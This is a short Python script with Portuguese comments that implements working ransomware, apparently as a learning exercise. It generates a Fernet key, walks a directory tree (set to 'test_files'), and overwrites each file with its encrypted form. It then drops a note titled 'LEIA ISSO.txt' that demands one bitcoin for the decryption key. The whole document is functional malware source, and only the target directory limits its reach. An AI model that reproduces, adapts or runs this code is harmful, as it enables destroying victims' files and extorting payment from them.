from cryptography.fernet import Fernet
import os 

#1. gerar uma chave de criptografia e salvar 
def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2 carregar a chae salva
def carregar_chave():
    with open("chave.key", "rb") as chave_file:
        return chave_file.read()

#3 criptografar um unico arquio 
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#4 encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                    lista.append(caminho)
    return lista

#5 mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados. Para descriptografá-los, você precisa pagar o resgate.")
        f.write("envie 1 bitcoin para o endereço abc e envie o comprovante!\n")
        f.write("depois disso, eniaremos a chave de descriptografia para você!\n")

#6 execução do código
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Seus arquivos foram criptografados.")

if __name__ == "__main__":
    main()